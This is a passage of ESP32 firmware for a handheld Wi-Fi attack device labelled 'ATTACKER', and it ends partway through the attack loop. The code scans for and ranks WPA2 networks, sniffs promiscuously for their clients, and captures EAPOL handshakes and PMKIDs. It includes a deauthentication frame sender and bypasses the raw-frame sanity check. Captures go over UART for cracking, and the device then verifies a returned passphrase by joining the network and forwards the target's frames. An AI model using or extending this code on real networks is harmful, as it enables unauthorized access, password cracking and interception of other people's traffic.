#include <string.h>
#include <stdio.h>
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "freertos/semphr.h"
#include "esp_wifi.h"
#include "esp_random.h"
#include "esp_mac.h"
#include "esp_log.h"
#include "esp_event.h"
#include "esp_netif.h"
#include "esp_timer.h"
#include "nvs_flash.h"
#include "driver/i2c_master.h"
#include "driver/uart.h"
#include "driver/gpio.h"

static const char *TAG = "ATTACKER";

// ─────────────── CONFIG ───────────────
#define UART_NUM        UART_NUM_1
#define UART_TX_PIN     17
#define UART_RX_PIN     18
#define UART_BAUD 115200
#define BACKHAUL_SSID "Redmi Note 13"

#define SDA_PIN_1 8
#define SCL_PIN_1 9
#define SDA_PIN_2 13
#define SCL_PIN_2 14
#define OLED_ADDR 0x3C

#define JOY_UP          15
#define JOY_DOWN        16
#define JOY_LEFT        5
#define JOY_RIGHT       6
#define JOY_MID         4

#define MENU_TIMEOUT_MS 15000
#define MENU_VISIBLE    6

#define FWD_RING_SIZE   16
#define FWD_FRAME_MAX   512
#define UART_LINE_MAX   2304
#define MAX_CANDIDATES  20
#define MAX_TRIED       20

#define PAIR_TIMEOUT_MS     15000
#define CAPTURE_TIMEOUT_MS  15000
#define PSK_TIMEOUT_MS      60000
#define VERIFY_TIMEOUT_MS   15000
#define USE_COMM_MAC_PROTECTION 0

//static const uint8_t COMM_MAC[6] = {
//    0xAA, 0xBB, 0xCC, 0xDD, 0xEE, 0xFF
//};

// ─────────────── Raw frame override ───────────────
int ieee80211_raw_frame_sanity_check(int32_t a, int32_t b, int32_t c) { return 0; }

// ─────────────── Types ───────────────

// ─────────────── Globals ───────────────
static i2c_master_bus_handle_t s_bus;
static i2c_master_dev_handle_t s_oled;

static volatile uint8_t ap_bssid[6];
static char             target_ssid[33];
static uint8_t          target_channel = 0;
static volatile uint8_t sta_mac[6];
static volatile uint8_t my_mac[6];
static volatile bool    sta_found = false;
static volatile bool    capture_on = false;

static volatile bool    m1_got = false, m2_got = false, pmkid_got = false;
static volatile int     m1_len = 0, m2_len = 0;
static volatile uint8_t m1_buf[384], m2_buf[384];
static volatile uint8_t m1_full[FWD_FRAME_MAX], m2_full[FWD_FRAME_MAX];
static volatile int     m1_full_len = 0, m2_full_len = 0;
static volatile uint8_t pmkid[16];

static volatile bool    fwd_active = false;
static uint8_t          fwd_ring[FWD_RING_SIZE][FWD_FRAME_MAX];
static uint16_t         fwd_ring_len[FWD_RING_SIZE];
static uint32_t         fwd_ring_ts[FWD_RING_SIZE];
static uint32_t attack_cycle = 0;
static uint32_t boot_nonce   = 0;
static volatile uint32_t fwd_ring_head = 0;
static volatile uint32_t fwd_ring_tail = 0;

static char             display_lines[8][48];
static SemaphoreHandle_t display_mutex;
static volatile bool    display_dirty = false;

static SemaphoreHandle_t psk_sem;
static volatile bool    psk_ready = false;
static char             psk_buf[68];

// Tried list — skip APs we've already attacked this round
static uint8_t tried_bssids[MAX_TRIED][6];
static int     tried_count = 0;

// ─────────────── 5x7 font ───────────────
static const uint8_t font5x7[95][5] = {
{0x00,0x00,0x00,0x00,0x00},{0x00,0x00,0x5F,0x00,0x00},{0x00,0x07,0x00,0x07,0x00},{0x14,0x7F,0x14,0x7F,0x14},{0x24,0x2A,0x7F,0x2A,0x12},
{0x23,0x13,0x08,0x64,0x62},{0x36,0x49,0x55,0x22,0x50},{0x00,0x05,0x03,0x00,0x00},{0x00,0x1C,0x22,0x41,0x00},{0x00,0x41,0x22,0x1C,0x00},
{0x14,0x08,0x3E,0x08,0x14},{0x08,0x08,0x3E,0x08,0x08},{0x00,0x50,0x30,0x00,0x00},{0x08,0x08,0x08,0x08,0x08},{0x00,0x60,0x60,0x00,0x00},
{0x20,0x10,0x08,0x04,0x02},{0x3E,0x51,0x49,0x45,0x3E},{0x00,0x42,0x7F,0x40,0x00},{0x42,0x61,0x51,0x49,0x46},{0x21,0x41,0x45,0x4B,0x31},
{0x18,0x14,0x12,0x7F,0x10},{0x27,0x45,0x45,0x45,0x39},{0x3C,0x4A,0x49,0x49,0x30},{0x01,0x71,0x09,0x05,0x03},{0x36,0x49,0x49,0x49,0x36},
{0x06,0x49,0x49,0x29,0x1E},{0x00,0x36,0x36,0x00,0x00},{0x00,0x56,0x36,0x00,0x00},{0x08,0x14,0x22,0x41,0x00},{0x14,0x14,0x14,0x14,0x14},
{0x00,0x41,0x22,0x14,0x08},{0x02,0x01,0x51,0x09,0x06},{0x32,0x49,0x79,0x41,0x3E},{0x7E,0x11,0x11,0x11,0x7E},{0x7F,0x49,0x49,0x49,0x36},
{0x3E,0x41,0x41,0x41,0x22},{0x7F,0x41,0x41,0x22,0x1C},{0x7F,0x49,0x49,0x49,0x41},{0x7F,0x09,0x09,0x09,0x01},{0x3E,0x41,0x41,0x51,0x73},
{0x7F,0x08,0x08,0x08,0x7F},{0x00,0x41,0x7F,0x41,0x00},{0x20,0x40,0x41,0x3F,0x01},{0x7F,0x08,0x14,0x22,0x41},{0x7F,0x40,0x40,0x40,0x40},
{0x7F,0x02,0x1C,0x02,0x7F},{0x7F,0x04,0x08,0x10,0x7F},{0x3E,0x41,0x41,0x41,0x3E},{0x7F,0x09,0x09,0x09,0x06},{0x3E,0x41,0x51,0x21,0x5E},
{0x7F,0x09,0x19,0x29,0x46},{0x26,0x49,0x49,0x49,0x32},{0x03,0x01,0x7F,0x01,0x03},{0x3F,0x40,0x40,0x40,0x3F},{0x1F,0x20,0x40,0x20,0x1F},
{0x3F,0x40,0x38,0x40,0x3F},{0x63,0x14,0x08,0x14,0x63},{0x03,0x04,0x78,0x04,0x03},{0x61,0x51,0x49,0x45,0x43},{0x00,0x7F,0x41,0x41,0x00},
{0x02,0x04,0x08,0x10,0x20},{0x00,0x41,0x41,0x7F,0x00},{0x04,0x02,0x01,0x02,0x04},{0x40,0x40,0x40,0x40,0x40},{0x00,0x03,0x05,0x00,0x00},
{0x20,0x54,0x54,0x54,0x78},{0x7F,0x48,0x44,0x44,0x38},{0x38,0x44,0x44,0x44,0x20},{0x38,0x44,0x44,0x48,0x7F},{0x38,0x54,0x54,0x54,0x18},
{0x08,0x7E,0x09,0x01,0x02},{0x18,0xA4,0xA4,0xA4,0x7C},{0x7F,0x08,0x04,0x04,0x78},{0x00,0x44,0x7D,0x40,0x00},{0x40,0x80,0x84,0x7D,0x00},
{0x7F,0x10,0x28,0x44,0x00},{0x00,0x41,0x7F,0x40,0x00},{0x7C,0x04,0x18,0x04,0x78},{0x7C,0x08,0x04,0x04,0x78},{0x38,0x44,0x44,0x44,0x38},
{0xFC,0x24,0x24,0x24,0x18},{0x18,0x24,0x24,0x18,0xFC},{0x7C,0x08,0x04,0x04,0x08},{0x48,0x54,0x54,0x54,0x24},{0x04,0x3F,0x44,0x40,0x20},
{0x3C,0x40,0x40,0x20,0x7C},{0x1C,0x20,0x40,0x20,0x1C},{0x3C,0x40,0x30,0x40,0x3C},{0x44,0x28,0x10,0x28,0x44},{0x1C,0xA0,0xA0,0xA0,0x7C},
{0x44,0x64,0x54,0x4C,0x44},{0x00,0x08,0x36,0x41,0x00},{0x00,0x00,0x7F,0x00,0x00},{0x00,0x41,0x36,0x08,0x00},{0x10,0x08,0x08,0x10,0x08},
};

// ─────────────── Render ───────────────
static void render_text(uint8_t *buf, int page, int xoff, const char *txt, int maxc) {
    for (int c = 0; c < maxc && txt[c]; c++) {
        char ch = txt[c];
        if (ch < 0x20 || ch > 0x7E) ch = ' ';
        const uint8_t *g = font5x7[(uint8_t)(ch - 0x20)];
        for (int i = 0; i < 5; i++) {
            int x = xoff + c*6 + i;
            if (x >= 0 && x < 128) buf[page*128 + x] = g[i];
        }
    }
}
static void render_frame(uint8_t *buf) {
    memset(buf, 0, 1024);
    for (int r = 0; r < 8; r++)
        render_text(buf, r, 0, display_lines[r], 21);
}

static void display_push(const char *msg) {
    if (xSemaphoreTake(display_mutex, pdMS_TO_TICKS(50)) != pdTRUE) return;
    for (int i = 0; i < 7; i++) memcpy(display_lines[i], display_lines[i+1], 48);
    strncpy(display_lines[7], msg, 47); display_lines[7][47] = 0;
    display_dirty = true;
    xSemaphoreGive(display_mutex);
}

// ─────────────── OLED ───────────────
static void ssd_cmd(i2c_master_dev_handle_t d, uint8_t c) {
    uint8_t b[2] = {0x00, c}; i2c_master_transmit(d, b, 2, pdMS_TO_TICKS(200));
}
static void ssd_data(i2c_master_dev_handle_t d, const uint8_t *buf, size_t len) {
    uint8_t chunk[129]; chunk[0] = 0x40;
    while (len) {
        size_t n = len > 128 ? 128 : len;
        memcpy(chunk+1, buf, n); i2c_master_transmit(d, chunk, n+1, pdMS_TO_TICKS(500));
        buf += n; len -= n;
    }
}
static void oled_init(i2c_master_dev_handle_t d) {
    static const uint8_t seq[] = {0xAE,0xD5,0x80,0xA8,0x3F,0xD3,0x00,0x40,0x8D,0x14,0x20,0x00,0xA1,0xC8,0xDA,0x12,0x81,0xCF,0xD9,0xF1,0xDB,0x40,0xA4,0xA6,0xAF};
    for (size_t i = 0; i < sizeof(seq); i++) ssd_cmd(d, seq[i]);
}
static void oled_flush(i2c_master_dev_handle_t d, const uint8_t *buf) {
    ssd_cmd(d, 0x21); ssd_cmd(d, 0); ssd_cmd(d, 127);
    ssd_cmd(d, 0x22); ssd_cmd(d, 0); ssd_cmd(d, 7);
    ssd_data(d, buf, 1024);
}

// ─────────────── UART helpers ───────────────
static void uart_send_line(const char *s) {
    uart_write_bytes(UART_NUM, s, strlen(s));
    uart_write_bytes(UART_NUM, "\n", 1);
}

// ─────────────── Auth mode string ───────────────
static const char* authmode_str(wifi_auth_mode_t m) {
    switch (m) {
        case WIFI_AUTH_OPEN:           return "OPEN";
        case WIFI_AUTH_WEP:            return "WEP";
        case WIFI_AUTH_WPA_PSK:        return "WPA";
        case WIFI_AUTH_WPA2_PSK:       return "WPA2";
        case WIFI_AUTH_WPA_WPA2_PSK:   return "WPA12";
        case WIFI_AUTH_WPA3_PSK:       return "WPA3";
        case WIFI_AUTH_WPA2_WPA3_PSK:  return "WPA23";
        default:                       return "?";
    }
}

// ─────────────── Tried list ───────────────
static bool is_tried(const uint8_t *bssid) {
    for (int i = 0; i < tried_count; i++)
        if (memcmp(tried_bssids[i], bssid, 6) == 0) return true;
    return false;
}
static void mark_tried(const uint8_t *bssid) {
    if (tried_count >= MAX_TRIED) return;
    if (is_tried(bssid)) return;
    memcpy(tried_bssids[tried_count++], bssid, 6);
}

// ─────────────── Score ───────────────
static int score_ap(const wifi_ap_record_t *ap) {
    if (strncmp((char*)ap->ssid, BACKHAUL_SSID, sizeof(BACKHAUL_SSID) - 1) == 0)
        return -30000;

    if (ap->authmode == WIFI_AUTH_OPEN) return -10000;
    if (ap->authmode == WIFI_AUTH_WEP)  return -5000;
    if (is_tried(ap->bssid))            return -20000;
    if (ap->primary > 14)               return -500;

    int base = 0;

    switch (ap->authmode) {
        case WIFI_AUTH_WPA2_PSK:      base = 200; break;
        case WIFI_AUTH_WPA_WPA2_PSK:  base = 150; break;
        case WIFI_AUTH_WPA2_WPA3_PSK: base = 100; break;
        case WIFI_AUTH_WPA3_PSK:      base = -50; break;
        default:                      base = 50;  break;
    }

    return base + ap->rssi;
}

// ─────────────── Scan and pick ───────────────
static int do_scan(wifi_ap_record_t **out, int *out_n) {
    wifi_scan_config_t cfg = {
        .ssid = NULL, .bssid = NULL, .channel = 0,
        .show_hidden = false, .scan_type = WIFI_SCAN_TYPE_ACTIVE,
    };
    if (esp_wifi_scan_start(&cfg, true) != ESP_OK) {
        ESP_LOGE(TAG, "scan failed");
        *out = NULL; *out_n = 0;
        return -1;
    }

    uint16_t count = 0;
    esp_wifi_scan_get_ap_num(&count);
    if (count == 0) { *out = NULL; *out_n = 0; return -1; }

    wifi_ap_record_t *aps = malloc(sizeof(wifi_ap_record_t) * count);
    if (!aps) { *out = NULL; *out_n = 0; return -1; }

    uint16_t got = count;
    esp_wifi_scan_get_ap_records(&got, aps);

    for (int i = 0; i < got; i++) {
        ESP_LOGI(TAG, "AP[%d] '%s' " MACSTR " ch=%d rssi=%d %s score=%d%s",
                 i, (char*)aps[i].ssid, MAC2STR(aps[i].bssid),
                 aps[i].primary, aps[i].rssi,
                 authmode_str(aps[i].authmode),
                 score_ap(&aps[i]),
                 is_tried(aps[i].bssid) ? " [tried]" : "");
    }

    *out = aps;
    *out_n = got;
    return 0;
}

// ─────────────── EAPOL parser ───────────────
static void parse_eapol(const uint8_t *f, int len) {
    for (int i = 24; i <= 26 && i + 8 <= len; i++) {
        if (f[i]==0xAA && f[i+1]==0xAA && f[i+2]==0x03 && f[i+3]==0x00 &&
            f[i+4]==0x00 && f[i+5]==0x00 && f[i+6]==0x88 && f[i+7]==0x8E) {
            const uint8_t *e = f + i + 8;
            int elen = len - i - 8;
            if (elen < 99) return;
            uint16_t ki = (e[5]<<8) | e[6];
            bool ack=(ki>>7)&1, mic=(ki>>8)&1, install=(ki>>6)&1, secure=(ki>>9)&1;
            int full_len = i + 8 + elen;
            if (full_len > FWD_FRAME_MAX) full_len = FWD_FRAME_MAX;

            if (ack && !mic && !m1_got && elen <= 384) {
                memcpy((void*)m1_buf, e, elen); m1_len = elen;
                memcpy((void*)m1_full, f, full_len); m1_full_len = full_len;
                m1_got = true;
            } else if (!ack && mic && !secure && !m2_got && elen <= 384) {
                memcpy((void*)m2_buf, e, elen); m2_len = elen;
                memcpy((void*)m2_full, f, full_len); m2_full_len = full_len;
                m2_got = true;
            }

            int kd_len = (e[97]<<8) | e[98];
            if (kd_len >= 22 && elen >= 99 + kd_len) {
                const uint8_t *kd = e + 99;
                for (int j = 0; j + 22 <= kd_len; j++) {
                    if (kd[j]==0xDD && kd[j+1]==0x14 && kd[j+2]==0x00 &&
                        kd[j+3]==0x0F && kd[j+4]==0xAC && kd[j+5]==0x04) {
                        for (int k = 0; k < 16; k++) pmkid[k] = kd[j+6+k];
                        pmkid_got = true; break;
                    }
                }
            }
            (void)install;
            return;
        }
    }
}

// ─────────────── Sniffer ───────────────
//static void sniffer_cb(void *buf, wifi_promiscuous_pkt_type_t type) {
//    const wifi_promiscuous_pkt_t *p = buf;
//    if (type != WIFI_PKT_DATA) return;
//    if (p->rx_ctrl.sig_len < 24) return;
//    const uint8_t *h = p->payload;
//    const uint8_t *dst = &h[4], *src = &h[10], *bssid = &h[16];
//	
//	if (src[0] & 0x01) return;
//
//	if (memcmp(dst, "\xFF\xFF\xFF\xFF\xFF\xFF", 6) == 0) return;
//
//	#if USE_COMM_MAC_PROTECTION
//	if (memcmp(src, COMM_MAC, 6) == 0) return;
//	#endif
//
//	memcpy((void*)sta_mac, src, 6);
//	sta_found = true;
//	
//    if (capture_on) parse_eapol(h, p->rx_ctrl.sig_len);
//
//    if (fwd_active && memcmp(bssid, (const void*)ap_bssid, 6) == 0) {
//        if (memcmp(src, (const void*)my_mac, 6) != 0 &&
//            memcmp(dst, (const void*)my_mac, 6) != 0) {
//            uint32_t head = fwd_ring_head;
//            uint32_t next = (head + 1) % FWD_RING_SIZE;
//            if (next != fwd_ring_tail) {
//                int cp = p->rx_ctrl.sig_len;
//                if (cp > FWD_FRAME_MAX) cp = FWD_FRAME_MAX;
//                memcpy(fwd_ring[head], p->payload, cp);
//                fwd_ring_len[head] = cp;
//                fwd_ring_ts[head]  = esp_timer_get_time() / 1000;
//                fwd_ring_head = next;
//            }
//        }
//    }
//
//    if (sta_found) return;
//    if (memcmp(bssid, (const void*)ap_bssid, 6) != 0) return;
//    if (memcmp(src, (const void*)my_mac, 6) == 0) return;
//    if (memcmp(src, (const void*)ap_bssid, 6) == 0) return;
//    if (src[0] & 0x01) return;
//    if (memcmp(dst, "\xFF\xFF\xFF\xFF\xFF\xFF", 6) == 0) return;
//    memcpy((void*)sta_mac, src, 6);
//    sta_found = true;
//}
static void sniffer_cb(void *buf, wifi_promiscuous_pkt_type_t type) {
    const wifi_promiscuous_pkt_t *p = buf;

    if (type != WIFI_PKT_DATA) return;
    if (p->rx_ctrl.sig_len < 24) return;

    const uint8_t *h = p->payload;
    const uint8_t *dst   = &h[4];
    const uint8_t *src   = &h[10];
    const uint8_t *bssid = &h[16];

    // 1. Always try to parse EAPOL while capturing
    if (capture_on) {
        parse_eapol(h, p->rx_ctrl.sig_len);
    }

    // 2. Forward frames from target BSSID after PSK is known
    if (fwd_active && memcmp(bssid, (const void*)ap_bssid, 6) == 0) {
        if (memcmp(src, (const void*)my_mac, 6) != 0 &&
            memcmp(dst, (const void*)my_mac, 6) != 0) {

            uint32_t head = fwd_ring_head;
            uint32_t next = (head + 1) % FWD_RING_SIZE;

            if (next != fwd_ring_tail) {
                int cp = p->rx_ctrl.sig_len;
                if (cp > FWD_FRAME_MAX) cp = FWD_FRAME_MAX;

                memcpy(fwd_ring[head], p->payload, cp);
                fwd_ring_len[head] = cp;
                fwd_ring_ts[head]  = esp_timer_get_time() / 1000;
                fwd_ring_head = next;
            }
        }
    }

    // 3. If client already found, do not keep overwriting it
    if (sta_found) return;

    // 4. Only discover clients associated with the selected target AP
    if (memcmp(bssid, (const void*)ap_bssid, 6) != 0) return;

    // 5. Ignore our own MAC
    if (memcmp(src, (const void*)my_mac, 6) == 0) return;

    // 6. Ignore the AP itself
    if (memcmp(src, (const void*)ap_bssid, 6) == 0) return;

    // 7. Ignore multicast/broadcast source
    if (src[0] & 0x01) return;

    // 8. Ignore broadcast destination
    if (memcmp(dst, "\xFF\xFF\xFF\xFF\xFF\xFF", 6) == 0) return;

    // 9. Optional COMM MAC protection
#if USE_COMM_MAC_PROTECTION
    if (memcmp(src, COMM_MAC, 6) == 0) return;
#endif

    // 10. This looks like a real client on the target AP
    memcpy((void*)sta_mac, src, 6);
    sta_found = true;
}

// deauth

__attribute__((unused))
static void send_deauth(const uint8_t *sta, const uint8_t *ap) {
    uint8_t f[26] = {0xC0,0x00,0x00,0x00, 0,0,0,0,0,0, 0,0,0,0,0,0, 0,0,0,0,0,0, 0x00,0x00,0x07,0x00};
    memcpy(&f[4], sta, 6); memcpy(&f[10], ap, 6); memcpy(&f[16], ap, 6);
    esp_wifi_80211_tx(WIFI_IF_STA, f, sizeof(f), false);
}

// ─────────────── UART messages ───────────────
static void uart_send_scan(const wifi_ap_record_t *ap) {
    char buf[256];
    int n = snprintf(buf, sizeof(buf),
        "S:{\"ssid\":\"%s\",\"bssid\":\"%02x%02x%02x%02x%02x%02x\","
        "\"ch\":%d,\"rssi\":%d,\"auth\":\"%s\"}",
        (char*)ap->ssid,
        ap->bssid[0],ap->bssid[1],ap->bssid[2],ap->bssid[3],ap->bssid[4],ap->bssid[5],
        ap->primary, ap->rssi, authmode_str(ap->authmode));
    if (n > 0) uart_send_line(buf);
}

static void make_sid(char *out, size_t max) {
    snprintf(out, max, "%08lx_%lu_%llu",
             (unsigned long)boot_nonce,
             (unsigned long)attack_cycle,
             (unsigned long long)(esp_timer_get_time() / 1000));
}

static void uart_send_capture(void) {
    static char buf[3072];
    char sid[32];
    make_sid(sid, sizeof(sid));
    int n = 0;

    if (pmkid_got) {
        n = snprintf(buf, sizeof(buf),
            "C:{\"sid\":\"%s\",\"t\":\"pmkid\","
            "\"ap\":\"%02x%02x%02x%02x%02x%02x\","
            "\"sta\":\"%02x%02x%02x%02x%02x%02x\",\"ssid\":\"%s\",\"pmkid\":\"",
            sid,
            ap_bssid[0],ap_bssid[1],ap_bssid[2],ap_bssid[3],ap_bssid[4],ap_bssid[5],
            sta_mac[0],sta_mac[1],sta_mac[2],sta_mac[3],sta_mac[4],sta_mac[5],
            target_ssid);
        for (int i = 0; i < 16; i++) n += snprintf(buf+n, sizeof(buf)-n, "%02x", pmkid[i]);
        n += snprintf(buf+n, sizeof(buf)-n, "\"}");
    } else if (m1_got && m2_got) {
        n = snprintf(buf, sizeof(buf),
            "C:{\"sid\":\"%s\",\"t\":\"eapol\","
            "\"ap\":\"%02x%02x%02x%02x%02x%02x\","
            "\"sta\":\"%02x%02x%02x%02x%02x%02x\",\"ssid\":\"%s\",\"m1\":\"",
            sid,
            ap_bssid[0],ap_bssid[1],ap_bssid[2],ap_bssid[3],ap_bssid[4],ap_bssid[5],
            sta_mac[0],sta_mac[1],sta_mac[2],sta_mac[3],sta_mac[4],sta_mac[5],
            target_ssid);
        for (int i = 0; i < m1_len; i++) n += snprintf(buf+n, sizeof(buf)-n, "%02x", m1_buf[i]);
        n += snprintf(buf+n, sizeof(buf)-n, "\",\"m2\":\"");
        for (int i = 0; i < m2_len; i++) n += snprintf(buf+n, sizeof(buf)-n, "%02x", m2_buf[i]);
        n += snprintf(buf+n, sizeof(buf)-n, "\"}");
    } else return;
    uart_send_line(buf);
}

static void uart_send_verify(const char *ssid, const char *ip, bool ok) {
    char buf[128];
    snprintf(buf, sizeof(buf),
        "V:{\"ssid\":\"%s\",\"ip\":\"%s\",\"ok\":%s}",
        ssid, ip ? ip : "", ok ? "true" : "false");
    uart_send_line(buf);
}

static void push_full_frame(const uint8_t *data, int len) {
    if (len <= 0 || len > FWD_FRAME_MAX) return;
    uint32_t head = fwd_ring_head;
    uint32_t next = (head + 1) % FWD_RING_SIZE;
    if (next == fwd_ring_tail) return;
    memcpy(fwd_ring[head], data, len);
    fwd_ring_len[head] = len;
    fwd_ring_ts[head]  = esp_timer_get_time() / 1000;
    fwd_ring_head = next;
}

// ─────────────── UART forward task ───────────────
static void uart_fwd_task(void *arg) {
    static char line[UART_LINE_MAX];
    while (1) {
        uint32_t tail = fwd_ring_tail;
        if (tail == fwd_ring_head) {
            vTaskDelay(pdMS_TO_TICKS(10));
            continue;
        }
        int clen = fwd_ring_len[tail];
        int n = snprintf(line, sizeof(line), "F:%lu,%d,",
                         (unsigned long)fwd_ring_ts[tail], clen);
        for (int i = 0; i < clen; i++)
            n += snprintf(line+n, sizeof(line)-n, "%02x", fwd_ring[tail][i]);
        line[n++] = '\n'; line[n] = 0;
        uart_write_bytes(UART_NUM, line, n);
        fwd_ring_tail = (tail + 1) % FWD_RING_SIZE;
    }
}

// ─────────────── UART receive task ───────────────
static void uart_rx_task(void *arg) {
    static char line[UART_LINE_MAX];
    static int  pos = 0;
    uint8_t buf[128];
    while (1) {
        int n = uart_read_bytes(UART_NUM, buf, sizeof(buf), pdMS_TO_TICKS(100));
        for (int i = 0; i < n; i++) {
            char c = (char)buf[i];
            if (c == '\n' || c == '\r') {
                if (pos > 0) {
                    line[pos] = 0;
					if (strncmp(line, "D:", 2) == 0) {
					    const char *msg = line + 2;
					    display_push(msg);

					    if (strncmp(msg, "PSK ", 4) == 0 && !psk_ready) {
					        strncpy(psk_buf, msg + 4, sizeof(psk_buf) - 1);
					        psk_buf[sizeof(psk_buf) - 1] = 0;
					        psk_ready = true;
					        xSemaphoreGive(psk_sem);
					    }
					}
                    pos = 0;
                }
            } else if (pos < (int)sizeof(line) - 1) {
                line[pos++] = c;
            }
        }
    }
}

// ─────────────── Verify PSK (briefly leave promisc, connect, report) ───────────────
static void verify_psk(const char *psk, const char *ssid) {
    ESP_LOGI(TAG, "verifying PSK for '%s'", ssid);
    display_push("VERIFY: leaving sniff");

    esp_wifi_set_promiscuous(false);
    esp_wifi_disconnect();
    vTaskDelay(pdMS_TO_TICKS(500));

    wifi_config_t wc = {0};
    strncpy((char*)wc.sta.ssid, ssid, sizeof(wc.sta.ssid) - 1);
    strncpy((char*)wc.sta.password, psk, sizeof(wc.sta.password) - 1);
    esp_wifi_set_config(WIFI_IF_STA, &wc);
    esp_wifi_connect();

    esp_netif_t *nf = esp_netif_get_handle_from_ifkey("WIFI_STA_DEF");
    esp_netif_ip_info_t ip;
    bool ok = false;
    char ip_str[16] = {0};

    TickType_t dl = xTaskGetTickCount() + pdMS_TO_TICKS(VERIFY_TIMEOUT_MS);
    while (xTaskGetTickCount() < dl) {
        if (esp_netif_get_ip_info(nf, &ip) == ESP_OK && ip.ip.addr) {
            snprintf(ip_str, sizeof(ip_str), IPSTR, IP2STR(&ip.ip));
            ok = true;
            break;
        }
        vTaskDelay(pdMS_TO_TICKS(200));
    }

    uart_send_verify(ssid, ip_str, ok);
    if (ok) {
        char l[48];
        snprintf(l, sizeof(l), "VERIFIED %s", ip_str);
        display_push(l);
    } else {
        display_push("VERIFY FAILED");
    }

    esp_wifi_disconnect();
    vTaskDelay(pdMS_TO_TICKS(500));
    psk_ready = false;
}
// ─────────────── Joystick ───────────────
static void joystick_init(void) {
    gpio_config_t io = {
        .pin_bit_mask = (1ULL << JOY_UP) | (1ULL << JOY_DOWN) |
                        (1ULL << JOY_LEFT) | (1ULL << JOY_RIGHT) |
                        (1ULL << JOY_MID),
        .mode         = GPIO_MODE_INPUT,
        .pull_up_en   = GPIO_PULLUP_ENABLE,
        .pull_down_en = GPIO_PULLDOWN_DISABLE,
        .intr_type    = GPIO_INTR_DISABLE,
    };
    gpio_config(&io);
}

// returns: 0=none 1=UP 2=DOWN 3=LEFT 4=RIGHT 5=MID  (LOW = pressed)
static int read_joystick(void) {
    static TickType_t last_press = 0;
    TickType_t now = xTaskGetTickCount();
    if (now - last_press < pdMS_TO_TICKS(200)) return 0;

    int v = 0;
    if      (gpio_get_level(JOY_UP)    == 0) v = 1;
    else if (gpio_get_level(JOY_DOWN)  == 0) v = 2;
    else if (gpio_get_level(JOY_LEFT)  == 0) v = 3;
    else if (gpio_get_level(JOY_RIGHT) == 0) v = 4;
    else if (gpio_get_level(JOY_MID)   == 0) v = 5;
    if (v) last_press = now;
    return v;
}

// ─────────────── Menu render ───────────────
static void render_menu(wifi_ap_record_t *aps, int count, int sel, int scroll) {
    if (xSemaphoreTake(display_mutex, pdMS_TO_TICKS(50)) != pdTRUE) return;
    memset(display_lines, 0, sizeof(display_lines));

    // Row 0: header
    snprintf(display_lines[0], 48, "%d APs  sel %d/%d", count, sel + 1, count);

    // Rows 1..6: 6 AP entries
    for (int i = 0; i < MENU_VISIBLE; i++) {
        int idx = scroll + i;
        if (idx >= count) continue;

        char ssid[13];
        strncpy(ssid, (char*)aps[idx].ssid, 12);
        ssid[12] = 0;
        if (ssid[0] == 0) strcpy(ssid, "<hidden>");

        snprintf(display_lines[i + 1], 48, "%c%2d %-12s ch%2d %d%s",
                 (idx == sel) ? '>' : ' ',
                 idx + 1,
                 ssid,
                 aps[idx].primary,
                 aps[idx].rssi,
                 is_tried(aps[idx].bssid) ? " *" : "  ");
    }

    // Row 7: footer
    snprintf(display_lines[7], 48, "MID=pick   auto 15s");

    display_dirty = true;
    xSemaphoreGive(display_mutex);
}

// ─────────────── Menu loop ───────────────
// Returns selected index, or -1 if user did nothing for MENU_TIMEOUT_MS.
static int run_menu(wifi_ap_record_t *aps, int count) {
    // start on the best non-tried
    int sel = 0, best = -99999;
    for (int i = 0; i < count; i++) {
        int s = score_ap(&aps[i]);
        if (s > best) { best = s; sel = i; }
    }
    int scroll = 0;
    TickType_t last_input = xTaskGetTickCount();

    while (1) {
        render_menu(aps, count, sel, scroll);

        int j = read_joystick();
        if (j == 1)       { if (sel > 0) sel--;                        last_input = xTaskGetTickCount(); }
        else if (j == 2)  { if (sel < count - 1) sel++;                last_input = xTaskGetTickCount(); }
        else if (j == 3)  { sel = (sel > 3) ? sel - 3 : 0;             last_input = xTaskGetTickCount(); }
        else if (j == 4)  { sel = (sel + 3 < count) ? sel + 3 : count - 1; last_input = xTaskGetTickCount(); }
        else if (j == 5)  { return sel; }   // MID = pick

        if (sel < scroll) scroll = sel;
        if (sel >= scroll + MENU_VISIBLE) scroll = sel - MENU_VISIBLE + 1;

        if (xTaskGetTickCount() - last_input > pdMS_TO_TICKS(MENU_TIMEOUT_MS))
            return -1;   // auto

        vTaskDelay(pdMS_TO_TICKS(60));
    }
}

// ─────────────── Attack task ───────────────
static void attack_task(void *arg) {
    int cycle = 0;
    while (1) {
        cycle++;
		attack_cycle = cycle;
        ESP_LOGI(TAG, "=== cycle %d (tried=%d) ===", cycle, tried_count);
        display_push("cycle: scanning");

        // Phase 0: reset radio state
        esp_wifi_set_promiscuous(false);
        fwd_active = false;
        vTaskDelay(pdMS_TO_TICKS(300));

        // Phase 1: scan and pick
		// Phase 1: scan + menu
		wifi_ap_record_t *aps = NULL;
		int n = 0;
		if (do_scan(&aps, &n) < 0 || n == 0) {
		    display_push("no APs");
		    if (aps) free(aps);
		    vTaskDelay(pdMS_TO_TICKS(3000));
		    continue;
		}

		display_push("scan done, menu");
		int sel = run_menu(aps, n);
		if (sel < 0) {
		    // timeout — auto-pick best non-tried
		    int best = -99999;
		    for (int i = 0; i < n; i++) {
		        int s = score_ap(&aps[i]);
		        if (s > best) { best = s; sel = i; }
		    }
		    if (best < -1000) {
		        display_push("no candidate");
		        free(aps);
		        vTaskDelay(pdMS_TO_TICKS(3000));
		        continue;
		    }
		    display_push("auto-picked");
		} else {
		    display_push("user-picked");
		}

		memcpy((void*)ap_bssid, aps[sel].bssid, 6);
		strncpy(target_ssid, (char*)aps[sel].ssid, sizeof(target_ssid) - 1);
		target_ssid[sizeof(target_ssid) - 1] = 0;
		target_channel = aps[sel].primary;
		if (strncmp(target_ssid, BACKHAUL_SSID, sizeof(BACKHAUL_SSID) - 1) == 0) {
		    display_push("blocked backhaul");
		    mark_tried((const uint8_t*)ap_bssid);
		    free(aps);
		    aps = NULL;
		    vTaskDelay(pdMS_TO_TICKS(1500));
		    continue;
		}

		char line[48];
		snprintf(line, sizeof(line), "pick ch%d %s",
		         target_channel, target_ssid[0] ? target_ssid : "<hidden>");
		display_push(line);
		uart_send_scan(&aps[sel]);
		free(aps);
		aps = NULL;

        // Phase 2: lock channel, promiscuous on
        esp_wifi_set_channel(target_channel, WIFI_SECOND_CHAN_NONE);
        wifi_promiscuous_filter_t pf = {
